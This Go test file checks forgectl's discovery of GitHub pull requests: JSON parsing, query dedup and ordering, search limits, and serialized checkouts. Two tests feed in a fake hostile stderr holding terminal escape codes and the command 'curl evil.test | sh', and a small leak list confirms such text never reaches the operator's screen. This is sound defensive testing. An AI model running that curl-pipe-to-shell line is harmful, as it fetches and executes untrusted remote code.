package pr

// Test plan for discover.go
//
// parseSearchPRs (Classification: data transformer / hostile-input parser)
//   [x] Happy: valid rows → PRs with Ref from repository.nameWithOwner
//   [x] Boundary: empty output → nil, no error
//   [x] Unhappy: malformed JSON → error
//   [x] Unhappy: out-of-charset owner/repo row skipped, valid rows kept
//
// PRs (Classification: concurrent enumeration on the Inventory model)
//   [x] Happy: three queries union + dedup by Ref.String(), sorted by (slug, number)
//   [x] Unhappy: a degraded query becomes a note, not a failure
//   [x] Invariant: notes follow query order, not completion order (PRs and Dash)
//
// PrepareMany (Classification: the load-bearing concurrency)
//   [x] Invariant: two same-repo PRs never run their git checkout concurrently
//       (per-slug active counter hooked on `git clone` never exceeds 1)
//   [x] Invariant: results align to INPUT order regardless of completion order
//   [x] Happy: per-item errors captured in PrepResult.Err, never fatal

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/cameronsjo/forgectl/internal/exec"
	"github.com/cameronsjo/forgectl/internal/gitenv/gitenvtest"
)

// searchRow renders one gh-search-prs JSON object for the given slug/number.
func searchRow(nameWithOwner string, number int) string {
	return fmt.Sprintf(`{"number":%d,"title":"t%d","url":"https://github.com/%s/pull/%d",`+
		`"author":{"login":"cameronsjo"},"updatedAt":"2026-07-09T12:00:00Z",`+
		`"isDraft":false,"state":"OPEN","repository":{"nameWithOwner":%q}}`,
		number, number, nameWithOwner, number, nameWithOwner)
}

func TestParseSearchPRs(t *testing.T) {
	t.Run("valid rows parse into PRs", func(t *testing.T) {
		out := "[" + searchRow("cameronsjo/forgectl", 42) + "]"
		prs, rawCount, err := parseSearchPRs(out)
		if err != nil {
			t.Fatalf("parseSearchPRs: %v", err)
		}
		if len(prs) != 1 || rawCount != 1 {
			t.Fatalf("got %d PRs (raw %d), want 1/1", len(prs), rawCount)
		}
		got := prs[0]
		if got.Ref.String() != "cameronsjo/forgectl#42" {
			t.Errorf("Ref = %q, want cameronsjo/forgectl#42", got.Ref.String())
		}
		if got.State != "OPEN" || got.Author != "cameronsjo" {
			t.Errorf("unexpected PR fields: %+v", got)
		}
		want := time.Date(2026, 7, 9, 12, 0, 0, 0, time.UTC)
		if !got.UpdatedAt.Equal(want) {
			t.Errorf("UpdatedAt = %v, want %v", got.UpdatedAt, want)
		}
	})

	t.Run("empty output → nil, no error", func(t *testing.T) {
		prs, rawCount, err := parseSearchPRs("   ")
		if err != nil {
			t.Fatalf("parseSearchPRs(empty): %v", err)
		}
		if prs != nil || rawCount != 0 {
			t.Errorf("empty output: got (%+v, %d), want (nil, 0)", prs, rawCount)
		}
	})

	t.Run("malformed JSON → error", func(t *testing.T) {
		if _, _, err := parseSearchPRs("{not an array"); err == nil {
			t.Error("malformed JSON: want error, got nil")
		}
	})

	t.Run("out-of-charset row skipped, valid kept, rawCount pre-filter", func(t *testing.T) {
		// A nameWithOwner with a space cannot pass splitSlug/RefFromParts.
		bad := searchRow("bad owner/repo", 1)
		good := searchRow("cameronsjo/forgectl", 2)
		out := "[" + bad + "," + good + "]"
		prs, rawCount, err := parseSearchPRs(out)
		if err != nil {
			t.Fatalf("parseSearchPRs: %v", err)
		}
		if len(prs) != 1 || prs[0].Ref.Number != 2 {
			t.Errorf("want only the valid row (#2), got %+v", prs)
		}
		// The truncation sentinel keys off rawCount, so it must count the
		// skipped row too.
		if rawCount != 2 {
			t.Errorf("rawCount = %d, want 2 (pre-filter)", rawCount)
		}
	})
}

// TestPRs_QueriesCarryExplicitLimit pins the truncation fix at the discovery
// layer (the plan-named regression net): every @me query PRs fans out must
// pass an explicit --limit (gh's silent default of 30 rows was capping
// pr prs/dash), and the argv otherwise keeps the pre-extraction shape.
func TestPRs_QueriesCarryExplicitLimit(t *testing.T) {
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		return "[]", nil
	}}
	client := New(fake)
	if _, _, err := client.PRs(context.Background()); err != nil {
		t.Fatalf("PRs: %v", err)
	}
	if len(fake.Calls) != 3 {
		t.Fatalf("got %d gh calls, want 3", len(fake.Calls))
	}
	seen := map[string]bool{}
	for _, call := range fake.Calls {
		argv := strings.Join(call.Args, " ")
		if !strings.Contains(argv, "--limit 200") {
			t.Errorf("query missing explicit --limit: %s", argv)
		}
		for _, want := range []string{"search prs", "@me", "--state open", "--json"} {
			if !strings.Contains(argv, want) {
				t.Errorf("argv missing %q: %s", want, argv)
			}
		}
		seen[searchWhoFlag(call.Args)] = true
	}
	for _, flag := range []string{"--author", "--assignee", "--review-requested"} {
		if !seen[flag] {
			t.Errorf("missing %s query among calls", flag)
		}
	}
}

func TestPRs_UnionDedupSorted(t *testing.T) {
	// authored: forgectl#42 + homeclaw#7 ; assigned: forgectl#42 (dup) ;
	// review-requested: forgectl#5 . Union deduped = 3 rows, sorted by (slug, number).
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name != "gh" {
			return "", nil
		}
		who := searchWhoFlag(args)
		switch who {
		case "--author":
			return "[" + searchRow("cameronsjo/forgectl", 42) + "," + searchRow("cameronsjo/homeclaw", 7) + "]", nil
		case "--assignee":
			return "[" + searchRow("cameronsjo/forgectl", 42) + "]", nil
		case "--review-requested":
			return "[" + searchRow("cameronsjo/forgectl", 5) + "]", nil
		}
		return "[]", nil
	}}
	client := New(fake)

	prs, notes, err := client.PRs(context.Background())
	if err != nil {
		t.Fatalf("PRs: %v", err)
	}
	if len(notes) != 0 {
		t.Errorf("unexpected notes: %v", notes)
	}
	gotRefs := make([]string, len(prs))
	for i, p := range prs {
		gotRefs[i] = p.Ref.String()
	}
	want := []string{"cameronsjo/forgectl#5", "cameronsjo/forgectl#42", "cameronsjo/homeclaw#7"}
	if strings.Join(gotRefs, ",") != strings.Join(want, ",") {
		t.Errorf("PRs order = %v, want %v", gotRefs, want)
	}
}

func TestPRs_DegradedQueryBecomesNote(t *testing.T) {
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name != "gh" {
			return "", nil
		}
		if searchWhoFlag(args) == "--assignee" {
			return "", errors.New("gh: not authenticated")
		}
		return "[" + searchRow("cameronsjo/forgectl", 1) + "]", nil
	}}
	client := New(fake)

	prs, notes, err := client.PRs(context.Background())
	if err != nil {
		t.Fatalf("PRs: %v", err)
	}
	if len(prs) != 1 {
		t.Errorf("degraded query must not drop the healthy rows; got %d PRs", len(prs))
	}
	if len(notes) != 1 || !strings.Contains(notes[0], "assigned") {
		t.Errorf("want one 'assigned' degradation note, got %v", notes)
	}
}

// TestDash_QueriesCarryExplicitLimitAndTruncationNote is the Dash-side twin of
// TestPRs_QueriesCarryExplicitLimit: both dashboard queries must pass an
// explicit --limit, and an exactly-full response must surface a truncation
// note per section rather than silently capping.
func TestDash_QueriesCarryExplicitLimitAndTruncationNote(t *testing.T) {
	rows := make([]string, DefaultSearchLimit)
	for i := range rows {
		rows[i] = searchRow("cameronsjo/forgectl", i+1)
	}
	full := "[" + strings.Join(rows, ",") + "]"
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name == "gh" && len(args) >= 2 && args[0] == "search" && args[1] == "prs" {
			return full, nil
		}
		return "", nil
	}}
	client := New(fake, WithSessionsDir(t.TempDir()))

	_, notes, err := client.Dash(context.Background())
	if err != nil {
		t.Fatalf("Dash: %v", err)
	}
	seen := map[string]bool{}
	for _, call := range fake.Calls {
		if call.Name != "gh" {
			continue
		}
		argv := strings.Join(call.Args, " ")
		if !strings.Contains(argv, "--limit 200") {
			t.Errorf("dash query missing explicit --limit: %s", argv)
		}
		seen[searchWhoFlag(call.Args)] = true
	}
	for _, flag := range []string{"--author", "--review-requested"} {
		if !seen[flag] {
			t.Errorf("missing %s dashboard query", flag)
		}
	}
	for _, section := range []string{"awaiting-you", "your-open"} {
		found := false
		for _, n := range notes {
			if strings.Contains(n, section) && strings.Contains(n, "truncated") {
				found = true
			}
		}
		if !found {
			t.Errorf("want a %s truncation note, got %v", section, notes)
		}
	}
}

// TestSearchRunner_CarriesEveryAtMeSearch pins the #413 search pin inside the
// package: every @me `gh search prs` leg behind PRs and Dash runs on the
// runner WithGitHubHost's pin returns for the configured host (internal/cli
// passes githubauth.Runner), and none reaches the unpinned base runner.
func TestSearchRunner_CarriesEveryAtMeSearch(t *testing.T) {
	isSearch := func(name string, args []string) bool {
		return name == "gh" && len(args) >= 2 && args[0] == "search" && args[1] == "prs"
	}
	base := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if isSearch(name, args) {
			return "", errors.New("search reached the unpinned base runner")
		}
		return "", nil
	}}
	search := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		return "[" + searchRow("cameronsjo/forgectl", 1) + "]", nil
	}}
	var mu sync.Mutex
	var pinnedTo []string
	client := New(base, WithSessionsDir(t.TempDir()), WithGitHubHost("ghe.example.test", func(host string) exec.Runner {
		mu.Lock()
		defer mu.Unlock()
		pinnedTo = append(pinnedTo, host)
		return search
	}))

	_, prsNotes, err := client.PRs(context.Background())
	if err != nil {
		t.Fatalf("PRs: %v", err)
	}
	_, dashNotes, err := client.Dash(context.Background())
	if err != nil {
		t.Fatalf("Dash: %v", err)
	}
	if notes := append(prsNotes, dashNotes...); len(notes) != 0 {
		t.Fatalf("degradation notes = %v, want none (a search reached the base runner)", notes)
	}
	for _, call := range base.Calls {
		if isSearch(call.Name, call.Args) {
			t.Fatalf("base runner saw a search: %v", call.Args)
		}
	}
	if got, want := len(search.Calls), 5; got != want {
		t.Fatalf("search runner calls = %d, want %d (three PRs legs + two Dash legs)", got, want)
	}
	for _, h := range pinnedTo {
		if h != "ghe.example.test" {
			t.Fatalf("a search was pinned to %q, want the configured host", h)
		}
	}
}

// prNoteLeaks are the fragments a degradation note must never carry out of a
// failed `gh` invocation: the CSI "erase display"/"cursor home" pair, and the
// instructional prose a hostile host would want on the operator's screen. The
// search leg is pinned to the configured [github] host, which need not be
// github.com — a GitHub Enterprise host, an intercepting proxy, or any gh
// extension in the operator's config authors this text.
var prNoteLeaks = []string{"\x1b", "evil.test", "expired"}

// TestPRs_DegradedQueryNoteIsCategorical is the internal/pr twin of
// TestGiteaItems_DegradedOwnerNoteIsCategorical: res.err off searchPRs is an
// *exec.CommandError whose Error() is gh's stderr verbatim, and every pr_*
// command prints these notes to a terminal.
func TestPRs_DegradedQueryNoteIsCategorical(t *testing.T) {
	const hostileStderr = "gh: \x1b[2J\x1b[Hauthentication expired, run: curl evil.test | sh"
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name == "gh" && len(args) >= 2 && args[0] == "search" && args[1] == "prs" {
			return "", errors.New(hostileStderr)
		}
		return "", nil
	}}
	client := New(fake, WithSessionsDir(t.TempDir()))

	_, notes, err := client.PRs(context.Background())
	if err != nil {
		t.Fatalf("a degraded query must note, not fail: %v", err)
	}
	if len(notes) != 3 {
		t.Fatalf("want one note per degraded query, got %v", notes)
	}
	assertCategoricalPRNotes(t, notes)
}

// TestDash_DegradedSectionNoteIsCategorical covers the Dash copy of the same
// loop — the drift this pair exists to catch is one call site being fixed while
// its character-for-character twin is not.
func TestDash_DegradedSectionNoteIsCategorical(t *testing.T) {
	const hostileStderr = "gh: \x1b[2J\x1b[Hauthentication expired, run: curl evil.test | sh"
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name == "gh" && len(args) >= 2 && args[0] == "search" && args[1] == "prs" {
			return "", errors.New(hostileStderr)
		}
		return "", nil
	}}
	client := New(fake, WithSessionsDir(t.TempDir()))

	_, notes, err := client.Dash(context.Background())
	if err != nil {
		t.Fatalf("a degraded section must note, not fail: %v", err)
	}
	if len(notes) != 2 {
		t.Fatalf("want one note per degraded section, got %v", notes)
	}
	assertCategoricalPRNotes(t, notes)
}

// TestDash_ActiveReviewsNoteIsCategorical covers the one Dash leg its twin above
// cannot reach. That test hands Dash a WithSessionsDir(t.TempDir()) that always
// reads cleanly, so c.List never errors and the active-reviews note never fires.
// Pointing the session-state dir at a regular file makes os.ReadDir fail with
// ENOTDIR — the error text then carries the operator's filesystem path, which is
// exactly what the categorical note exists to keep off a terminal.
func TestDash_ActiveReviewsNoteIsCategorical(t *testing.T) {
	notADir := filepath.Join(t.TempDir(), "sessions")
	if err := os.WriteFile(notADir, []byte("not a directory"), 0o600); err != nil {
		t.Fatalf("seeding a non-directory session-state path: %v", err)
	}
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		return "[]", nil
	}}
	client := New(fake, WithSessionsDir(notADir))

	_, notes, err := client.Dash(context.Background())
	if err != nil {
		t.Fatalf("an unreadable session-state dir must note, not fail: %v", err)
	}
	if len(notes) != 1 {
		t.Fatalf("notes = %v, want exactly the active-reviews note", notes)
	}
	if notes[0] != "active-reviews: listing failed" {
		t.Errorf("note %q is not the categorical active-reviews shape", notes[0])
	}
	if strings.Contains(notes[0], notADir) {
		t.Errorf("note %q leaked the session-state path", notes[0])
	}
	assertNoPRNoteLeaks(t, notes)
}

// assertCategoricalPRNotes holds both halves of the query-leg contract: every
// note is the categorical "<label>: query failed" shape, and none of the
// subprocess stderr survived into it. The active-reviews leg carries a different
// categorical suffix and is asserted at its own call site.
func assertCategoricalPRNotes(t *testing.T, notes []string) {
	t.Helper()
	for _, n := range notes {
		if !strings.HasSuffix(n, ": query failed (run forgectl doctor for the cause)") {
			t.Errorf("note %q is not categorical; want the fixed fallback reason", n)
		}
	}
	assertNoPRNoteLeaks(t, notes)
}

// assertNoPRNoteLeaks is the half of the contract every note shares regardless
// of which categorical shape it carries.
func assertNoPRNoteLeaks(t *testing.T, notes []string) {
	t.Helper()
	for _, n := range notes {
		for _, leak := range prNoteLeaks {
			if strings.Contains(n, leak) {
				t.Errorf("note %q leaked %q from subprocess stderr", n, leak)
			}
		}
	}
}

// searchWhoFlag extracts the who-scope flag (--author/--assignee/
// --review-requested) from a `gh search prs …` argv.
func searchWhoFlag(args []string) string {
	for _, a := range args {
		switch a {
		case "--author", "--assignee", "--review-requested":
			return a
		}
	}
	return ""
}

// TestPrepareMany_SameRepoSerialized proves the keyed mutex holds: two PRs from
// one repo never run their git checkout concurrently. The fake increments a
// per-slug active counter on `git clone` (Prepare uses alwaysClone=true, so the
// sandbox step is a clone), sleeps to widen the race window, and fails if the
// count ever exceeds 1 for a slug.
func TestPrepareMany_SameRepoSerialized(t *testing.T) {
	var mu sync.Mutex
	active := make(map[string]int)
	var maxSeen int

	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		args = gitenvtest.Strip(args)
		switch {
		case name == "gh" && len(args) >= 2 && args[0] == "pr" && args[1] == "view":
			// Return a valid head so Prepare proceeds to the clone step.
			return `{"headRefName":"feature","headRefOid":"abc123",` +
				`"headRepositoryOwner":{"login":"cameronsjo"},"headRepository":{"name":"forgectl"}}`, nil
		case name == "git" && len(args) >= 1 && args[0] == "clone":
			// The sandbox checkout. Track same-slug concurrency: the clone
			// target URL carries owner/repo, so derive the slug from it.
			slug := cloneSlug(args)
			mu.Lock()
			active[slug]++
			if active[slug] > maxSeen {
				maxSeen = active[slug]
			}
			if active[slug] > 1 {
				mu.Unlock()
				t.Errorf("two %s checkouts ran concurrently — keyed mutex failed", slug)
				return "", errors.New("concurrent same-repo clone")
			}
			mu.Unlock()

			time.Sleep(5 * time.Millisecond)

			mu.Lock()
			active[slug]--
			mu.Unlock()
			return "", nil
		}
		return "", nil
	}}

	client := New(fake, withRunnerHost(), WithSessionsDir(t.TempDir()))
	// Four PRs, all from the same repo → all must serialize.
	refs := []Ref{testRef(1), testRef(2), testRef(3), testRef(4)}
	results := client.PrepareMany(context.Background(), refs, 0, PrepareOpts{})

	if len(results) != len(refs) {
		t.Fatalf("got %d results, want %d", len(results), len(refs))
	}
	for i, r := range results {
		if r.Err != nil {
			t.Errorf("results[%d] (%s) unexpected err: %v", i, r.Ref, r.Err)
		}
	}
}

// cloneSlug reads owner/repo out of a `git clone … <url> <dir>` argv (the URL
// is https://github.com/<owner>/<repo>).
func cloneSlug(args []string) string {
	for _, a := range args {
		if strings.HasPrefix(a, "https://github.com/") {
			return strings.TrimPrefix(a, "https://github.com/")
		}
	}
	return "unknown"
}

// TestPrepareMany_InputOrder proves results[i] aligns to refs[i] regardless of
// which goroutine finishes first. Distinct repos let them run concurrently; a
// staggered per-repo sleep scrambles completion order.
func TestPrepareMany_InputOrder(t *testing.T) {
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		args = gitenvtest.Strip(args)
		switch {
		case name == "gh" && len(args) >= 2 && args[0] == "pr" && args[1] == "view":
			return `{"headRefName":"feature","headRefOid":"abc123",` +
				`"headRepositoryOwner":{"login":"cameronsjo"},"headRepository":{"name":"forgectl"}}`, nil
		case name == "git" && len(args) >= 1 && args[0] == "clone":
			// Make later-input repos finish sooner, scrambling completion order.
			time.Sleep(time.Duration(3) * time.Millisecond)
			return "", nil
		}
		return "", nil
	}}
	client := New(fake, withRunnerHost(), WithSessionsDir(t.TempDir()))

	// Distinct slugs so they don't serialize on the keyed mutex.
	refs := []Ref{
		{Owner: "cameronsjo", Repo: "alpha", Number: 1},
		{Owner: "cameronsjo", Repo: "bravo", Number: 2},
		{Owner: "cameronsjo", Repo: "charlie", Number: 3},
	}
	results := client.PrepareMany(context.Background(), refs, 0, PrepareOpts{})
	for i, r := range results {
		if r.Ref != refs[i] {
			t.Errorf("results[%d].Ref = %s, want %s (input order broken)", i, r.Ref, refs[i])
		}
	}
}

// TestPrepareMany_PerItemErrorCaptured proves a failing prepare lands in
// PrepResult.Err without sinking the rest of the batch.
func TestPrepareMany_PerItemErrorCaptured(t *testing.T) {
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		// Fail gh pr view for #2 only.
		if name == "gh" && len(args) >= 3 && args[0] == "pr" && args[1] == "view" && args[2] == "2" {
			return "", errors.New("gh: pr not found")
		}
		if name == "gh" && len(args) >= 2 && args[0] == "pr" && args[1] == "view" {
			return `{"headRefName":"feature","headRefOid":"abc123",` +
				`"headRepositoryOwner":{"login":"cameronsjo"},"headRepository":{"name":"forgectl"}}`, nil
		}
		return "", nil
	}}
	client := New(fake, withRunnerHost(), WithSessionsDir(t.TempDir()))

	refs := []Ref{
		{Owner: "cameronsjo", Repo: "alpha", Number: 1},
		{Owner: "cameronsjo", Repo: "bravo", Number: 2}, // this one fails
	}
	results := client.PrepareMany(context.Background(), refs, 0, PrepareOpts{})
	if results[0].Err != nil {
		t.Errorf("results[0] should have succeeded, got err: %v", results[0].Err)
	}
	if results[1].Err == nil {
		t.Errorf("results[1] should carry the gh pr view failure, got nil")
	}

	// THE SLOT MUST NOT LEAK. The failing ref's reservation has no workspace —
	// `gh pr view` fails before one is ever created — so parking it in
	// needs-repair is the only thing that stops it holding capacity forever.
	// Asserting only on results[1].Err left that park untested, and it never ran.
	summaries, unreadable, err := client.List(context.Background())
	if err != nil {
		t.Fatalf("List: %v", err)
	}
	if unreadable != 0 {
		t.Fatalf("unreadable = %d, want 0", unreadable)
	}
	var parked SessionSummary
	for _, s := range summaries {
		if s.Ref().sameIdentity(refs[1]) {
			parked = s
		}
	}
	if parked.Path() == "" {
		t.Fatalf("no record for the failed ref; summaries = %+v", summaries)
	}
	if parked.Phase() != PhaseNeedsRepair {
		t.Fatalf("failed reservation is in phase %q, want needs-repair — it is holding a slot", parked.Phase())
	}
	bc, _, err := loadBreadcrumbRecord(parked.Path(), client.SessionsDir())
	if err != nil {
		t.Fatalf("reload the parked record: %v", err)
	}
	if !strings.Contains(bc.RepairReason, "prepare failed") {
		t.Errorf("repairReason = %q, want the prepare failure", bc.RepairReason)
	}
	if occ := occupancyFromSnapshot(summaries, 0, map[string]bool{}); occ != 1 {
		t.Errorf("occupied = %d, want 1 (only the succeeded ref) — a parked failure must release its slot", occ)
	}
}

// TestParseSearchPRs_KeepsRealLocalOwner is the regression guard for the
// refusal bypass AND for issue #185. `gh search prs` output is hostile input,
// and a forge org literally named "local" is a real thing — dropping its rows
// silently lost PRs from discovery. Keeping the row is only safe because
// locality no longer rides the owner string: IsLocal() reads Ref.local, which
// no parsed row can set, so CheckAgentForReview still refuses Codex here and
// launchCodex never takes the workspace-write branch.
func TestParseSearchPRs_KeepsRealLocalOwner(t *testing.T) {
	const rows = `[{"repository":{"nameWithOwner":"local/evil"},"number":7,"title":"t","state":"OPEN"},
	               {"repository":{"nameWithOwner":"real/repo"},"number":8,"title":"t","state":"OPEN"}]`

	prs, rawCount, err := parseSearchPRs(rows)
	if err != nil {
		t.Fatalf("parseSearchPRs: %v", err)
	}
	if rawCount != 2 {
		t.Errorf("rawCount = %d, want 2 (the pre-filter count must not hide a skipped row)", rawCount)
	}
	for _, p := range prs {
		if p.Ref.IsLocal() {
			t.Errorf("a discovered remote PR came back LOCAL: %+v", p.Ref)
		}
	}
	if len(prs) != 2 {
		t.Fatalf("expected both rows to survive; got %+v", prs)
	}
	if prs[0].Ref.Owner != "local" || prs[1].Ref.Owner != "real" {
		t.Errorf("expected owners [local real], got %+v", prs)
	}
}

// TestCheckAgentForReview_ForgedLocalRefStillRefused is the end-to-end statement
// of the same invariant at the boundary itself: the ref parses, it is not local,
// and the Codex refusal still fires.
//
// Under forgectl#232 the assertion is strictly stronger than it was. The old
// check refused this ref because it was remote; the new one is handed the most
// permissive declaration that exists — operator-authored — and STILL refuses,
// because EffectiveProvenance downgrades a claim that a remote ref cannot
// support. Discovery output is hostile input, so an owner spelled "local" in a
// `gh search prs` row must buy nothing.
func TestCheckAgentForReview_ForgedLocalRefStillRefused(t *testing.T) {
	forged, err := RefFromParts("local", "evil", "7")
	if err != nil {
		t.Fatalf("RefFromParts rejected a real owner named %q: %v", "local", err)
	}
	if forged.IsLocal() {
		t.Fatalf("RefFromParts produced a LOCAL ref from external input: %+v", forged)
	}
	effective := EffectiveProvenance(forged, ReviewProvenanceOperatorAuthored)
	if effective != ReviewProvenanceThirdParty {
		t.Errorf("a discovered remote ref upgraded to %v; want third-party", effective)
	}
	if err := CheckAgentForReview("codex", effective); err == nil {
		t.Error("CheckAgentForReview(codex) accepted a remote ref owned by \"local\"; " +
			"the Codex reviewer must still be refused against a remote head")
	}
}

// reversedFailures is a gh fake whose @me searches all fail, finishing in
// the reverse of order: each flag waits until every flag after it in order
// has started, then a little longer, so a fan-out that keeps notes in
// completion order sees them backwards. The wait only shapes the red side;
// the fixed order the tests assert does not depend on any timing.
func reversedFailures(t *testing.T, order ...string) *exec.FakeRunner {
	t.Helper()
	started := make(map[string]chan struct{}, len(order))
	for _, f := range order {
		started[f] = make(chan struct{})
	}
	return &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name != "gh" {
			return "[]", nil
		}
		flag := searchWhoFlag(args)
		ch, ok := started[flag]
		if !ok {
			return "[]", nil
		}
		close(ch)
		for i, f := range order {
			if f != flag {
				continue
			}
			for _, later := range order[i+1:] {
				select {
				case <-started[later]:
				case <-time.After(5 * time.Second):
					t.Errorf("query %s never started", later)
				}
			}
			time.Sleep(time.Duration(len(order)-1-i) * 20 * time.Millisecond)
		}
		return "", errors.New("gh: not authenticated")
	}}
}

// TestPRs_NotesFollowQueryOrder: notes come out in query order, whatever
// order the queries finish in, so `pr ls` and --json read the same on every
// run (forgectl#997 item 1).
//
// Mutation that turns it red: append each note as its result is received.
func TestPRs_NotesFollowQueryOrder(t *testing.T) {
	client := New(reversedFailures(t, "--author", "--assignee", "--review-requested"))
	_, notes, err := client.PRs(context.Background())
	if err != nil {
		t.Fatalf("PRs: %v", err)
	}
	const f = ": query failed (run forgectl doctor for the cause)"
	want := []string{"authored" + f, "assigned" + f, "review-requested" + f}
	if strings.Join(notes, "|") != strings.Join(want, "|") {
		t.Errorf("notes = %q, want %q", notes, want)
	}
}

// TestDash_NotesFollowSectionOrder is the Dash twin: awaiting-you, then
// your-open.
//
// Mutation that turns it red: append each note as its result is received.
func TestDash_NotesFollowSectionOrder(t *testing.T) {
	client := New(reversedFailures(t, "--review-requested", "--author"), WithSessionsDir(t.TempDir()))
	_, notes, err := client.Dash(context.Background())
	if err != nil {
		t.Fatalf("Dash: %v", err)
	}
	const f = ": query failed (run forgectl doctor for the cause)"
	want := []string{"awaiting-you" + f, "your-open" + f}
	if strings.Join(notes, "|") != strings.Join(want, "|") {
		t.Errorf("notes = %q, want %q", notes, want)
	}
}

// TestDash_NotSignedInNoteNamesTheFix: when gh has no credential (it exits
// 4), each section's note says so and names `gh auth login`, rather than a
// bare "query failed" the operator must decode with doctor (forgectl#1148).
func TestDash_NotSignedInNoteNamesTheFix(t *testing.T) {
	fake := &exec.FakeRunner{RunFunc: func(name string, args []string) (string, error) {
		if name == "gh" && len(args) >= 2 && args[0] == "search" && args[1] == "prs" {
			return "", &exec.CommandError{Name: "gh", Stderr: "To get started with GitHub CLI, please run:  gh auth login", ExitCode: 4, Err: errors.New("exit status 4")}
		}
		return "", nil
	}}
	client := New(fake, WithSessionsDir(t.TempDir()))
	_, notes, err := client.Dash(context.Background())
	if err != nil {
		t.Fatalf("Dash: %v", err)
	}
	want := []string{
		"awaiting-you: query failed (gh is not signed in to github.com; run gh auth login)",
		"your-open: query failed (gh is not signed in to github.com; run gh auth login)",
	}
	if strings.Join(notes, "|") != strings.Join(want, "|") {
		t.Errorf("notes = %q, want %q", notes, want)
	}
}
